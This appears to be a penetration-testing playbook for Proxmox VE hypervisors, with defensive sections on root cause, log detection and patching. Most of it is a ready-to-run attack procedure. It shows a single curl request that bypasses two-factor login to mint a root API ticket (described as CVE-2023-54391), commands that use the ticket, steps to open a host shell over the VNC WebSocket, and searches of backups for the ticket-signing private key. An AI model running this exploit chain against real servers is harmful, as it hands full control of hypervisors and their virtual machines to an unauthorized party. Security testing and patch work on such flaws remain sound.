# Proxmox VE Management Plane Pentest Playbook

## Surface Identification

**When to use:** Target hosts expose an HTTPS management interface that presents a Proxmox login page, or you detect port 8006 in scope.

| Item | Value |
|---|---|
| Service | `pveproxy` (HTTPS + API) |
| Default port | TCP 8006 |
| Auth endpoints | `POST /api2/json/access/ticket` |
| State-changing calls | require `CSRFPreventionToken` + `PVEAuthCookie` |
| Console transport | `wss://<host>:8006/api2/json/nodes/<node>/vncwebsocket` |

Actions:
1. Fingerprint the service from the outside.
2. Confirm management-plane scope with the client before any state-changing call.

```bash
nmap -Pn -sV -p8006 <target>
curl -skI https://<target>:8006/
```

## Authenticated Node Console via VNC WebSocket

**When to use:** You hold a session with `Sys.Console` on `/nodes/<node>` and need an interactive shell on the hypervisor host itself.

Preconditions: valid session ticket with `Sys.Console` on `/nodes/<node>`; a console ticket bound to the same user and node; root shell commands remain restricted to `root@pam` even for other realms.

Actions:
1. Create the shell proxy and capture the returned port and ticket.
2. Upgrade to the WebSocket endpoint with those values.
3. Note the returned port identifies the proxy only — it does not mean TCP 5900 is externally reachable.

```bash
# step 1: obtain port + vnc ticket
curl -sk -X POST "$BASE/api2/json/nodes/<node>/vncshell" \
  -H "Cookie: PVEAuthCookie=$TICKET" \
  -H "CSRFPreventionToken: $CSRF" \
  -d 'websocket=1'
```

```bash
# step 2: websocket upgrade
wss://<host>:8006/api2/json/nodes/<node>/vncwebsocket?port=<port>&vncticket=<ticket>
```

Distinguish from a **guest** console: `/nodes/<node>/qemu/<vmid>/vncwebsocket` reaches the guest only. A vncwebsocket request on the node route does not demonstrate guest-to-host escape.

## Exposed Host Backups and Ticket-Signing Keys

**When to use:** You have (or suspect) low-privilege read access to a host or a backup directory on a Proxmox cluster.

Preconditions: authorized read of the filesystem or archive; root-only permissions on the live key are bypassed if a copy is readable.

Key locations:

| Path | Note |
|---|---|
| `/etc/pve/priv/authkey.key` | live ticket-signing private key, root-only |
| `/etc/pve/priv/` | pmxcfs private tree |
| `pve-host-*.tar.gz` | host config archive, may reproduce the path |
| `proxmox_backup_*.tar.gz` | backup archive, may reproduce the path |
| archived `/var/lib/pve-cluster/config.db` | may hold a copy in pmxcfs tree |

Actions:
1. Enumerate archive and backup readability by the current user — file permissions on the live key do not protect a readable copy.
2. Confirm membership of the archive (does it actually contain the key path?) without assuming from the filename.
3. Check key age and whether the current ticket-verification boundary still accepts it.
4. Avoid printing private-key content during routine enumeration.
5. Report exposed authentication material and drive rotation per the Proxmox recovery plan.

```bash
id; ls -l /etc/pve/priv/ 2>/dev/null
find / -maxdepth 4 \( -name 'pve-host-*.tar.gz' -o -name 'proxmox_backup_*.tar.gz' \) 2>/dev/null
tar -tzf pve-host-<file>.tar.gz 2>/dev/null | grep -i 'authkey\|priv/'
```

## TFA State Confusion to a Full API Ticket (CVE-2023-54391 / PSA-2026-00043-1)

**When to use:** You need to determine whether an unauthenticated attacker can mint a full privileged session. Preconditions for success: target runs `libpve-access-control >= 7.0-7` and `< 8.0.4`; the target account has **no** second factor configured for login (default installs include `root@pam`); TCP 8006 is reachable directly or via a reverse proxy. Supported PVE releases are not affected.

Actions:
1. Confirm the installed package version — package and platform versions correlate loosely, so check the package, not just the release string.
2. Send a single forged-challenge ticket request. `password` may be arbitrary; `tfa-challenge` only needs to be non-empty.
3. Read the response: vulnerable → HTTP 200 with `data.username`, signed `data.ticket`, `data.CSRFPreventionToken`, and a capability map; patched → HTTP 401.
4. Treat any returned ticket as a normal, immediately usable session (not an intermediate MFA ticket).

```bash
dpkg-query -W -f '${Version}\n' libpve-access-control
pveversion -v
```

```bash
curl -sk -X POST 'https://<target>:8006/api2/json/access/ticket' \
-H 'Content-Type: application/x-www-form-urlencoded' \
--data 'username=root@pam&password=x&tfa-challenge=1'
```

5. Confirm the ticket works against a privileged, read-only API call.

```bash
BASE='https://<target>:8006'
RESP="$(curl -sk -X POST "$BASE/api2/json/access/ticket" \
  --data 'username=root@pam&password=x&tfa-challenge=1')"
TICKET="$(jq -r '.data.ticket' <<<"$RESP")"
CSRF="$(jq -r '.data.CSRFPreventionToken' <<<"$RESP")"

curl -sk "$BASE/api2/json/nodes" -H "Cookie: PVEAuthCookie=$TICKET"
```

## Root-Cause Chain (Reusable Bug Pattern)

**When to use:** You are code-reviewing an auth flow or generalizing this bug class to other products: client-selected auth state plus fail-open null handling.

Vulnerable chain:
1. Supplying `tfa-challenge` selects the second-factor branch, so execution never reaches the realm plugin's password validator.
2. For accounts lacking the legacy `keys` field, `user_get_tfa()` returns `undef` before loading the modern `priv/tfa.cfg` object.
3. `authenticate_2nd_new_do()` sees undefined config and returns before `verify_ticket($tfa_challenge, 0, $username)` validates signature and user binding.
4. The caller reads the missing pending-TFA value as "authentication complete" and mints a full ticket for the attacker-selected identity.

Generalized test checklist:

| Test class | Action |
|---|---|
| State ordering | Force a later auth state without completing earlier ones |
| Signed-field mutation | empty, arbitrary, cross-user, expired, replayed challenge values |
| MFA metadata variants | absent, empty, disabled, migrated, directory-synced |
| Fail-closed check | every null/error result must abort before session creation |

## Detection

**When to use:** Triaging a suspected exploitation or hunting for attempts on an EOL cluster.

Actions:
1. Search `pveproxy` access logs and syslog for `POST /api2/json/access/ticket` carrying `tfa-challenge`.
2. Prioritize HTTP 200 ticket creation from unexpected sources.
3. Look for `root@pam` authentication succeeding without the expected preceding flow.
4. Follow on with terminal, permissions, VM, storage, backup, migration, networking, and power-management API calls.
5. On patched hosts, bursts of HTTP 401 to the same endpoint suggest attempts — expect false positives from normal failed logins and broken clients.

```bash
grep -R 'tfa-challenge' /var/log/pve/ /var/log/syslog 2>/dev/null
grep -R 'access/ticket' /var/log/pve/pveproxy-access.log 2>/dev/null | awk '$9==200'
```

## Remediation

**When to use:** You own or advise on the host, or you need to validate that a fix took effect.

Actions:
1. Upgrade to a supported release with `libpve-access-control >= 8.0.4`.
2. For an affected EOL install that cannot be upgraded immediately, apply Proxmox's stop-gap patch: insert challenge verification before the vulnerable second-factor branch, confirm three matching calls exist, then reload both services.

```bash
sed -i.bck 's/^\t# This is the 2nd factor, use the password for the OTP response.$/\tverify_ticket($tfa_challenge, 0, $username);\n\t# This is the 2nd factor, use the password for the OTP response./' /usr/share/perl5/PVE/AccessControl.pm

grep -n 'verify_ticket($tfa_challenge, 0, $username)' /usr/share/perl5/PVE/AccessControl.pm | wc -l
systemctl reload-or-restart pvedaemon pveproxy
```

3. Reduce exposure independently of patching: restrict TCP 8006 to trusted admin networks. For a localhost-only deployment, set `LISTEN_IP="127.0.0.1"` in `/etc/default/pveproxy`, restart `pveproxy`, and reach the console via VPN or SSH tunnel.

```bash
echo 'LISTEN_IP="127.0.0.1"' >> /etc/default/pveproxy
systemctl restart pveproxy
```
